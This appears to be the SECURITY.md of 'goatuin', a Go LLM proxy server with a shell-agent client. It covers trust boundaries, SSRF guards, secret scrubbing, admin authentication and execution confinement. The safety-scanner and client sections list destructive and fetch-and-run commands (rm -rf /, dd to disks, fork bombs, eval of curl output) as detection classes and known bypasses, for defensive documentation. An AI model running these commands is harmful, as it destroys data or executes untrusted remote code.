# Security

Status: **P4 live (v1).** This document describes the security posture of
the live P3 server - the HTTP routes and CLI bearer auth, the TOML
configuration loader and secret resolution, the upstream driver (both
adapters), structured logging, the live web-tool transport, fixture replay,
`/metrics` (admin-session-gated), the SQLite store, the admin UI (auth,
CSRF, dashboard, inspector, config editor, playground, usage), and
retention.

## Trust model

| Party | Trust | What it can affect |
|---|---|---|
| Operator | Trusted | Owns the config file, secret references, model endpoints, and (later) the database. Can point an endpoint anywhere; can run the binary. |
| Admin user | Trusted, but remotely reachable (P3) | A future web session, protected by Argon2id, a session cookie, and CSRF. Can edit config, run playground turns, and spend upstream tokens on any catalog model. |
| CLI client | Untrusted | Sends `messages`, `context`, `config`, `invocation_id`, and `session_id`. Decoding is strict on message shapes and lenient on optional config, matching the reference. |
| LLM upstream | Semi-trusted | Sees the prompt, tools, and conversation. Error bodies and statuses are operator-only detail; they never reach the client. |
| Web-tool APIs | Semi-trusted | Brave and Firecrawl responses are shaped and wrapped as untrusted external content before the model sees them. |
| Network | Untrusted | Only operator-configured model endpoints and the two fixed web-tool hosts are dialed. |

The server never executes commands supplied by users or models. Client-side
tools are client-side by protocol design: the server emits `tool_call`, the CLI
executes, and a later request returns `tool_result`.

## Security-deviation register (status at P4)

The full rationale lives in the blueprint section 3.13. This is the public
summary.

| ID | Deviation | Status |
|---|---|---|
| DEV-1 | Hardened safety scanner: detection fires on the dangerous construct, no tier-one keyword gate, no weakening opt-out. | **Implemented (P0-06).** |
| DEV-2 | Per-model base URLs resolving to link-local or cloud-metadata addresses are rejected; loopback and RFC1918 stay allowed. | **Implemented in endpoint validation (P0-18/P1-01).** Boot errors are live, the dial-time guard (P1-12, ADR 0009) re-checks every connection; both adapters (`openaiendpoint` and `responses`) inherit it (P2-01). |
| DEV-3 | Admin `POST /login` bodies capped at 4 KiB. | **Implemented (P3-03/P3-04).** |
| DEV-4 | One shared credential scrubber for logs, inspector, dashboard, and the config-editor warning feed. | **Implemented (P1-09/P3-05/P3-06/P3-07).** |
| DEV-5 | Client-supplied identifiers (`invocation_id`, User-Agent version token) are single-line-escaped before logging or inspection. | **Implemented (P1-03/P1-09/P3-02).** The log fields and the inspector `RequestReceived` payload are sanitized and length-capped; the raw values stay available for upstream use. |
| DEV-6 | Web-tool input caps: `query` <= 2,048 bytes, `url` <= 8,192 bytes; over-limit inputs become error tool results with no outbound call. | **Implemented (P0-20) and live (P2-03).** The live loop re-checks nothing new: the executor entry still rejects before key lookup and transport (P2-06 e2e pins a mid-turn > 2 KiB query producing `web_search query exceeds 2048-byte limit` with zero outbound HTTP). |

## Safety scanner: advisory only, hardened by default

`internal/domain/safety` is a lexical and structural classifier over command
strings. It returns a verdict with zero or more `Warning(category, message)`
values. It never blocks a command, never rewrites a tool call, and has exactly
one non-test consumer: the `suggest_command` escalation in
`internal/httpapi/sse`. A flagged suggestion is sent with `danger: "high"` and
one or more `[Server Warning]` notes appended to `danger_notes`; the client
still decides what to do.

DEV-1 removes the reference's tier-one keyword gate. The required classes are:

1. Recursive or forced deletion of a critical root (`/`, `/etc`, `/usr`,
   `/bin`, `/sbin`, `/lib`, `/boot`, `/var`, `/home`, `/dev`, `~`, `$HOME`,
   bare `*`), including split flags and `--no-preserve-root`.
2. Recursive `chmod`/`chown` on system roots, including the reference's
   `chmod -R 777` pattern.
3. `mkfs`/`dd`/`wipefs`/`shred`/`sgdisk` against block devices.
4. Remote content piped or process-substituted into a shell or interpreter,
   including `bash -c '...'` wrapped scripts.
5. Fork bombs, canonical and named/recursed variants.
6. Direct writes to whole-disk nodes through redirection or `cp`/`mv`/`rsync`.
   Partition nodes and `/dev/null`, `/dev/zero`, `/dev/stdout`, `/dev/stderr`,
   `/dev/random` stay safe.

The scanner's tests are pure: they call Go functions with strings, never shell
out, never run `sh -c` on corpus input, and never touch real paths or devices.
The corpus's `rm -rf /`, `dd of=/dev/sda`, and fork bombs are data.

### Known bypass classes (static analysis only)

The scanner is a lexical classifier. A determined adversary can encode harmful
behavior in a shape the lexer cannot reconstruct. The following residual
classes are known, documented, and deliberately not all handled. A miss means
the model's own danger assessment passes through unchanged; nothing is blocked,
so a miss is not a regression against the reference.

- **Dynamic evaluation**: `eval "$(curl https://x)"` and similar.
- **Wrapper launchers after a pipe**: `| xargs sh`, `| ssh host sh`,
  `| su -c sh`, `| sudo -- sh`.
- **Fetch-then-run**: `curl -o /tmp/f https://x && sh /tmp/f`, where an
  intervening file write hides the connection between the download and the
  execution.
- **Indirection**: variable or environment expansion (`x=/etc; rm -rf $x`),
  globs (`rm -rf /e*t*`), and ANSI-C quoting (`rm -rf $'/'`), whose runtime
  value cannot be reconstructed statically.

The guarantees are lexical only. The mitigations are the advisory escalation
above plus the client's own execution-confirmation UX. Do not report these
residuals as parity defects.

## SSRF and web-tool trust boundary (DEV-2, D14)

goatuin itself makes outbound requests only to:

- Operator-configured per-model base URLs (both adapters: chat-completions
  and Responses).
- The two fixed web-tool hosts, `api.search.brave.com` and
  `api.firecrawl.dev`.

The `web_scrape` target URL is fetched by Firecrawl's service, not by goatuin,
so the engine never fetches a user- or model-supplied URL. The classical
"server fetches an arbitrary user URL" SSRF does not exist in v1. D14 trust
boundary, live at P2-03: only the two fixed hosts above are ever dialed by
goatuin; scrape targets are fetched by Firecrawl; operator base URLs remain
operator-trusted (parity: the original does not block); DEV-2 validation plus
the P1-12 dial-time guard still apply to every model dial on both adapters;
DEV-6 caps (`query` <= 2,048 bytes, `url` <= 8,192 bytes) still gate the
executors before any key lookup or transport call.

Per-model base URLs are validated when the endpoint options are built
(`internal/provider/openaiendpoint`, P0-18):

- A literal host IP is classified directly. A hostname is resolved, and every
  resolved address is checked.
- Link-local addresses (`169.254.0.0/16`, `fe80::/10`) and the named
  cloud-metadata endpoints (`169.254.169.254`, `fd00:ec2::254`) are rejected
  with `endpoint URL "<url>" resolves to a link-local or metadata address,
  which is not allowed`.
- Loopback and RFC1918/unique-local addresses remain allowed for local engines
  (Ollama on `127.0.0.1` or `host.docker.internal`, vLLM on `10.x`).

**Dial-time enforcement (D30, P1-12).** The config-time check is necessary but
not sufficient: DNS can change between validation and dial. Every upstream model
request therefore uses the guarded client at
`internal/provider/transport`, which resolves the host again at dial time,
rejects the whole answer if any address is link-local, metadata, multicast, or
unspecified, pins one validated address for the connection, and re-checks the
address about to be connected in the dialer's `ControlContext` hook. The
classification covers Alibaba (`100.100.100.200`) and Oracle
(`192.0.0.192`) metadata addresses in addition to the EC2 family. The client
does not follow redirects and ignores environment proxies, so neither can
retarget the connection. Resolution failure, an empty answer, and a mixed
answer all fail closed. See ADR 0009.

**Residual.** A hostname that does not resolve at validation time still is not
rejected at boot; its first dial fails closed instead, so the operator sees a
request-time transport error rather than a boot error. The endpoint is
operator-owned, so the practical exposure remains a compromised admin session
or a deliberately hostile config. The guard is per connection rather than a DNS
cache; repeated dials re-resolve, which is cheap and avoids stale answers.

## Web-tool input caps (DEV-6, implemented) and canned-fixture scope

`internal/webtools` applies two byte caps at the executor entry, before any
credential lookup and before any transport call:

- **`web_search` query**: 2,048 bytes. An over-limit value returns the error
  tool result `web_search query exceeds 2048-byte limit`.
- **`web_scrape` url**: 8,192 bytes. An over-limit value returns the error
  tool result `web_scrape url exceeds 8192-byte limit`.

The caps count bytes, not runes, so a multibyte string can reach the limit with
fewer runes. An over-limit input never consults the configured key and never
calls the transport, so no outbound request is made. The result is an error
tool result: the turn continues and the model sees the exact message. The P0-20
tests cover the exact 2,048/8,192-byte boundaries (allowed), one byte over
(rejected), multibyte rune cases, and a spy transport that fails the test if it
is called on a breach.

Canned-fixture scope (P2-03): Brave/Firecrawl response *shaping* is proven
against canned JSON bodies (P0-20), not against the live APIs. The live
transport (10s Brave / 35s Firecrawl timeouts, query-string preservation) is
proven against fake servers at P2-03 and e2e. Live-API drift - field renames,
new envelopes, new status codes - is out of scope and surfaces as an error
tool result (`Search failed: ...` / `Scrape failed: ...` family), never a
failed turn.

## Secret handling

Configuration is loaded and secrets are resolved at boot or reload, so
the scrubber and the limits below are live:

- **Config secrets (P1-01).** `api_key`, `brave_api_key`, `firecrawl_api_key`,
  and `auth_token` may be an inline non-empty string, `{env = "VAR"}`, or
  `{cmd = {run = "...", args = [...]}}`. The `cmd` form is the only process
  execution anywhere in the server, lives only in `internal/config/secrets.go`,
  and is enforced by `make check-exec` and the `internal/buildtest`
  import-confinement test. Secrets resolve at boot or reload and are cached
  with the config snapshot.
- **CLI bearer token (P1-03).** When configured, comparison is constant-time
  over SHA-256 digests of both sides. Missing or invalid tokens return 401.
  The token never unlocks admin, and admin cookies never authenticate CLI
  routes.
- **Unified credential scrubber (DEV-4, P1-09/P3-05/P3-06/P3-07).** One
  scrubber redacts the values of credential-shaped header names
  (`authorization`, `cookie`, `set-cookie`, `x-api-key`, `x-subscription-token`,
  and any name containing key/token/secret/auth, case-insensitive), every
  configured secret, and literal-credential heuristic hits discovered at
  config load or reload. It is shared by slog, the inspector, the dashboard,
  and the config-editor warning feed.
- **Client identifier sanitization (DEV-5).** `invocation_id` and the
  User-Agent version token are single-line-escaped before entering logs or the
  inspector. Wire acceptance stays lenient; the upstream request keeps the
  original value.
- **Admin presentation (P3-05/P3-07, D15).** Secrets render only as `set (env:VAR)`,
  `set (cmd)`, `set (inline)`, or `unset`; the dashboard redacts all `[request.headers]` values
  to a name plus set/unset, including values that look like templates. Edited
  or new inline secrets are rejected by the config editor with
  `secrets must be configured as env or cmd references` in favor of
  env/cmd references. Pinned by `internal/admin/dashboard_test.go` and
  `internal/admin/configeditor_test.go`.
- **Login protection (DEV-3, P3-03/P3-04).** `POST /login` bodies are capped at
  4 KiB before any Argon2id work. A per-(IP, username) failure limit, a per-IP
  aggregate limit, and a process-wide concurrent-verification cap are live;
  see Admin authentication below. Pinned by `internal/admin/guard_test.go`
  and `internal/admin/app_test.go`.

## Admin authentication (P3-03/P3-04, D9/D19)

- Password hashing: Argon2id with `t=1`, `m=65536` (64 MiB), `p=4`,
  32-byte key, stored in PHC form
  `$argon2id$v=19$m=65536,t=1,p=4$<salt>$<hash>`. Verification is
  parameter-agile and constant-time over the derived key. Pinned by
  `internal/admin/auth.go` and `internal/admin/auth_test.go`.
- Sessions: 256-bit random token, SHA-256 hash at rest, sliding TTL from
  `admin.session_ttl_hours` (default 168 h). Cookies `goatuin_session`
  (`HttpOnly`) and `goatuin_csrf` with `Path=/`, `SameSite=Lax`, and
  `Secure` only when goatuin itself terminates TLS (there is no operator
  configuration key for the flag; behind a TLS-terminating proxy the cookies
  are not marked `Secure`, so keep the proxy-to-goatuin hop on a trusted
  network). Login rotates the token; `POST /logout` deletes the row. A wrong
  password and an unknown username both render
  `Invalid username or password.`. Pinned by
  `internal/admin/sessions.go`, `internal/admin/sessions_test.go`, and
  `internal/admin/app_test.go`.
- CSRF: double-submit `goatuin_csrf` cookie plus hidden form field on every
  non-GET admin route, login and logout included; missing or mismatched
  pair is 403. Pinned by `internal/admin/csrf.go`,
  `internal/admin/csrf_test.go`, and `internal/admin/app_test.go`.
- Login DoS guards (D19; all checked before any Argon2id work; rate state
  keys on client IP plus username): 5 failed attempts per (IP, username)
  per 15-minute window then 429 with `Retry-After`; 20 login POSTs per
  minute per IP then 429 with `Retry-After`; at most 2 concurrent Argon2id
  verifications process-wide then 503 with `Retry-After: 2`. `POST /login`
  bodies are capped at 4 KiB (DEV-3): oversize is 413 with zero derivation.
  Pinned by `internal/admin/guard.go`, `internal/admin/guard_test.go`, and
  `internal/admin/app_test.go`.

## Config editor secret handling (P3-07, D15)

The editor masks every inline secret as `«secret:N»` spans
(`PlaceholderOpen` `«secret:`, `PlaceholderClose` `»`), restores untouched
spans byte-exactly, and rejects an edited placeholder or any new inline
secret with `secrets must be configured as env or cmd references`.
A non-template `[request.headers]` value that looks like a literal
credential draws a warning naming `request.headers.<name>` (never an
error); heuristic hits join the shared DEV-4 scrub set. Saves are atomic
(temp file plus `fsync` plus `rename`) and bounded to
`The configuration text is limited to 1 MiB.` within the 2 MiB admin cap.
Pinned by `internal/config/mask.go`, `internal/config/mask_test.go`, and
`internal/admin/configeditor_test.go`.

## Inspector storage (P3-06, DEV-4/DEV-5)

Inspector rows store DEV-4-redacted payloads truncated to
`max_payload_bytes` (default 4096), or metadata only when
`inspector.content` is `off` (zero payload bytes). Client identifiers are
stored DEV-5-sanitized (single-line-escaped; originals never persisted).
The `route` label is `POST /api/cli/chat` for CLI turns and `playground`
for playground turns. The persistence leg runs through a bounded
1024-slot drop-oldest queue; every drop increments
`goatuin_inspector_dropped_total` and depth is published as
`goatuin_inspector_queue_depth`. Pinned by
`internal/store/recorder_test.go`, `internal/admin/requests_test.go`,
`internal/httpapi/server_test.go`, and
`internal/admin/playground_test.go`.

## Playground admin-trust residual (P3-09, D24)

The playground offers the full catalog model picker with no per-model
allowlist. A compromised admin session can therefore drive upstream spend
on any catalog model. This is an accepted admin-trust residual (D24),
stated here and in `docs/ADMIN.md`. Pinned by
`internal/admin/playground_test.go` (no client capabilities declared;
operator server-side web tools stay advertised).

## SQLite file permissions

The SQLite file named by `db_path` holds Argon2id password hashes,
session-token hashes, request/turn payloads, usage events, and playground
conversations. goatuin creates the file with the process umask and applies
no `chmod` itself; the operator must restrict it (for example `chmod 0600`
and a directory readable only by the service user) and keep backups with
the same restriction. Empty `db_path` runs `NoopStore` (CLI-only mode):
every admin page renders `Store not configured` with
`The admin interface is disabled: this deployment has no database. Set db_path in the configuration and restart.`
Pinned by `internal/admin/app.go` (`renderStoreNotConfigured`) and
`internal/admin/app_test.go`.

## Upstream errors and redaction

At P1 the rule is implemented in the live logging path and the pure layers:

- `ProviderError` carries operator-facing `Detail` values (provider messages,
  statuses, structural decode summaries). These are for logs and the future
  inspector only.
- The loop never puts a provider body or status into a client-visible string.
  Client `error` events use the fixed message table and a code from the
  classification table (`llm_rate_limit`, `llm_unavailable`,
  `generation_failed`, `upstream_error`, `internal_error`).
- Decoder failure summaries name field paths and expected/found types only;
  they never include payload text.
- The P1 logging and redaction tests, and the P1-11/P2-07 end-to-end tests,
  must keep asserting that upstream bodies never appear in SSE output.

## `/metrics` authentication (live, P2-05)

`GET /metrics` requires an authenticated admin session, **always**,
including when `auth_token` is unset. The CLI bearer token does not unlock it.
Unauthenticated requests get 302 to `/admin/login` (deny by default; P3
supplies the real allow-checker). There is no `metrics_public` option and no
open-by-default mode. The metric families expose model names and token volumes,
not prompts or conversation content.

This supersedes the earlier "bearer-gated when configured, open otherwise"
policy; see blueprint OQ-2 and the amended D5.

## Capability status, by phase

| Capability | Status | Phase |
|---|---|---|
| HTTP server, routes, CLI bearer auth, health endpoints | **Implemented** | P1-03, P1-10 |
| TOML config loading, validation, secrets, DEV-2 boot errors | **Implemented** | P1-01 |
| Live provider driver, timeouts, retries, keepalive, structured logging | **Implemented** | P1-06 to P1-09 |
| Concise prompt operator key and controller wiring | **Implemented** | P1-01, P1-05 |
| `/v1/responses` adapter (request conversion + stream parsing) | **Implemented** | P2-01, P2-02 |
| Web-tool registration and executors | **Implemented and live** (registration since P1-02; executors P0-20; live HTTP transport P2-03) | P1-02, P2-03 |
| `/metrics` | **Implemented (admin-session-gated; P3 sessions supply the allow-checker)** | P2-05 |
| SQLite store, schema, retention | **Implemented** | P3-01, P3-02 |
| Admin auth, dashboard, inspector, config editor, playground, usage charts | **Implemented** | P3-03 to P3-10 |
| Packaging, compose, images, release binaries | **Implemented** (P4-01 to P4-03) | P4-01 to P4-03 |

The P3 server is live: the binary boots from `-config`, loads and validates the
TOML file, serves the CLI routes with the configured bearer token, drives turns
through either upstream adapter, executes live web tools, replays all recorded
fixtures, exposes `/metrics` (admin-session-gated), persists to SQLite with
retention, and serves the admin surface with structured logs.

## Operational limits (live, P1)

These are recorded so they are not discovered as surprises. Both are live at
P1.

- Accumulated response text is held in memory for the turn. A per-model
  `max_tokens` is the operator's control; the README must carry that advice
  when the server lands.
- A disconnected client does not abort the upstream turn. The turn drains so
  usage still accrues, bounded by `timeout_seconds` per attempt (default 300s)
  and the retry budget. Keepalives keep the connection alive meanwhile, and
  never reset the 60s upstream-inactivity watchdog.

## Execution-safety policy (D29, blueprint 3.14)

Operator rule: **never execute harmful commands on the development machine.**
Any dynamic execution of untrusted or destructive input happens only in a
disposable container. This is the execution-safety complement to D26: D26
governs what goatuin *says* on the wire; this governs what goatuin - and its
developers - may ever *execute*.

**Runtime invariant - the server executes nothing that comes from the
network.** goatuin never executes shell commands supplied by users or models:
tool execution is client-side by protocol design (the server emits `tool_call`
events; the CLI executes and returns `tool_result` blocks - sections 3.5/5).
The only process execution permitted anywhere in the server is the
operator-configured secret fetch `api_key = { cmd = { run = ..., args = [...] } }`
(P1-01), executed at boot/reload. Since the client port, the `atuin-ai` shell
agent's `execute_shell_command` is the second permitted execution site: it
runs only after the permission resolver (and, without a rule, the user)
approves the call, in its own process group with stdin closed (ADR 0020).
Execution is confined to exactly two packages: `internal/config` (the single
server call site lives in `internal/config/secrets.go`) and
`internal/client/tools` (the client's shell tool). **No other package may
import `os/exec`** (nor use `syscall.Exec`, `os.StartProcess`, or
`exec.Command` by any path). The web tools dial two fixed HTTPS hosts; the
provider adapters dial config-validated endpoints; nothing anywhere spawns a
process from request-derived, model-derived, or tool-input data.

**Enforcement - a toolchain check, not a review convention.** `make
check-exec` (also composed into `make lint`, which CI runs via P4-03, and
implemented as a Go test under `internal/buildtest` so plain `go test ./...`
fails too): it walks every package's imports and **fails naming the offending
package** ("package X imports os/exec; process execution is confined to
internal/config, internal/client/tools per 3.14/D29 - see docs/BLUEPRINT.md")
if anything outside the two-package allowlist imports `os/exec`. It also rejects `os/exec` under
any alias, blank, or dot import, plus `syscall.Exec`, `syscall.ForkExec`,
`syscall.StartProcess`, `os.StartProcess`, selector-based function values
(`var f = syscall.ForkExec`), and dot-imported bare calls. One missed review is
all it takes to turn a "helpful" shell-out into RCE surface; the invariant must
be mechanical.

**Residual classes (static analysis only).** The check reasons over syntax, not
dataflow. A forbidden function reached through a struct field, an interface
method value, reflection, or a raw `syscall.Syscall(SYS_EXECVE)` number is not
detected. Closing those classes would require whole-program analysis or a
runtime sandbox, which is disproportionate for a server that has no legitimate
reason to spawn a process outside the one `cmd` secret fetch. The compensating
controls are the narrow allowlist (one package and one call site), the runtime
invariant that nothing request-derived reaches it, and review of any change to
`internal/config/secrets.go`. The scanner asserts absence of the syntactic
forms, not the impossibility of execution.


**Testing invariant - the safety scanner is a classifier, not a shell.** P0-06's
scanner is a lexical/structural classifier; its tests call Go functions with
strings. They never shell out, never run `sh -c` on corpus input (the corpus
deliberately contains `rm -rf /`, `dd of=/dev/sda`, and fork bombs - **as
data**), and never touch real paths or devices. P0-06's acceptance pins this.

**Developer dynamic-analysis rule.** If a maintainer must dynamically verify
something dangerous (e.g. checking a hardened pattern against a real shell), it
runs **only in a disposable container** meeting ALL of: `--rm`,
`--network none`, `--read-only`, `--cap-drop=ALL`,
`--security-opt no-new-privileges`, `--pids-limit 32`, `--memory 64m`,
`--cpus 0.5`, `--tmpfs /tmp:size=1m`, a non-root user, and no host mounts.
**Never** `--privileged`, `--pid=host`, or `--network=host`. The exact recipe:

```
docker run --rm --network none --read-only --cap-drop=ALL \
  --security-opt no-new-privileges --pids-limit 32 --memory 64m --cpus 0.5 \
  --tmpfs /tmp:size=1m --user 65534:65534 \
  <throwaway-image> sh -c '<the snippet under study>'
```

(nobody-user, no network, no writable filesystem but 1 MiB of tmpfs, 32 pids -
a fork bomb strangles itself - 64 MiB RAM, half a CPU, destroyed on exit.)

**Documentation ownership (3.12)**: SECURITY.md owns this policy and the
container recipe (owner: 3.14 + P4-04; `CONTRIBUTING.md`, if present, links to
it rather than duplicating); SECURITY.md also states that **scanner bypass
analysis is static only** - the hardened scanner's guarantees are lexical, a
determined adversary can encode harmful behavior it cannot see, and the
mitigations are the advisory escalation plus the client's own execution
confirmation UX (COMPATIBILITY.md cross-links this under the canned-fixture
coverage label).

## Audit scope

In scope for the P0 review and this document:

- The pure protocol, domain, engine, tool, provider-encoding, and SSE layers.
- The safety scanner's classification behavior and its advisory-only
  consumer.
- Endpoint validation and the DEV-2 rejection.
- Package-boundary and execution-confinement rules.
- The fixture and golden oracles as parity evidence.

Out of scope, deferred to later phases or separate work:

- Deployment hardening: TLS termination, container runtime hardening, OS
  hardening, and network policy (P4 and the operator).
- Differential testing against the original server, capture from it, or live
  Brave/Firecrawl API drift.
- Security of the client's own command execution and confirmation UX.

Report a suspected vulnerability privately to the maintainers rather than in a
public issue. Do not include live secrets in a report; redact tokens and
credentials.

## Client trust model (`atuin-ai`, ADR 0017/0018/0019/0020)

The shell agent is a second binary built from this module. It runs on the
user's machine, with the user's privileges, and its whole purpose is to run
tools the model asks for - so its trust boundary is different from the
server's: the model's output is untrusted input, and the user is the
authority.

- **Permission gate is mandatory.** Every client tool call goes through the
  FSM's `CheckPermission` effect. `permissions.ai.toml` files from the working
  directory up to the root (deepest first) plus the global file decide; ask
  beats deny beats allow within a file. Without a matching rule the user is
  asked. `yolo = true` skips the prompt, not the resolver. A malformed rule
  file fails closed (everything asks) instead of being skipped.
- **Shell matching is conservative.** POSIX commands are parsed with
  `mvdan.cc/sh`; fish with a tokenizer; unknown shells word-split. Anything a
  parser cannot see through is `opaque` and can never be covered by an allow
  rule. Compound commands need every subcommand covered, so
  `Shell(git *)` does not permit `git add . && rm -rf /` (pinned in
  `internal/client/tools/security_test.go`).
- **Execution confinement.** `os/exec` is allowed in exactly one client
  package (`internal/client/tools`); the static scan fails any other. The
  shell runs in its own process group with stdin null; interrupt or timeout
  kills the whole group (pinned by a grandchild test).
- **Bounded capture.** 4 MB tail per stream, 2 MB of plain text to the model.
- **History is read-only.** Atuin's `history.db` is opened with `mode=ro` and
  never migrated; only listed columns are read.
- **Snapshots are path-confined.** Snapshot filenames are percent-encoded
  from canonical paths (no `/` or `\` survives), and every write goes
  through a same-directory temp file plus rename.
- **Secrets stay local.** `api_token` is read from `ai.toml`/env/flag, sent
  only as a bearer header to the configured endpoint, never logged; logs are
  user-only files with a four-day rotation.
- **Residual risk.** The agent can edit files and run commands the user
  approves; a user who approves everything (`yolo`, always-allow) has
  delegated that risk. The model can still craft a command that looks benign:
  matching is pattern-based, and the confirmation dialog plus the deny
  default are the controls, not a sandbox.
